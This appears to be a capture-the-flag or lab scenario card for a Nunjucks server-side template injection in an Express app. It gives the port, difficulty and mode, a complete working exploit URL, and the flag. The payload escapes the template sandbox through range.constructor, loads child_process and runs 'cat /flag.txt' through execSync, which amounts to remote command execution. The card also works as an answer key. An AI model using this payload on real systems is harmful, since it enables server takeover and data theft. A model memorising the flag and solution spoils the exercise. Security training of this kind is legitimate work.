# Scenario 111 — Nunjucks SSTI in Express app

**Port:** 8111 · **Difficulty:** medium · **Mode:** black-box · **Vuln:** SSTI-NJ

```
/preview?t={{range.constructor("return process.mainModule.require(\"child_process\").execSync(\"cat /flag.txt\")")()}}
```

## Flag
`FLAG{f3325c17908c8674d29258223162f373}`
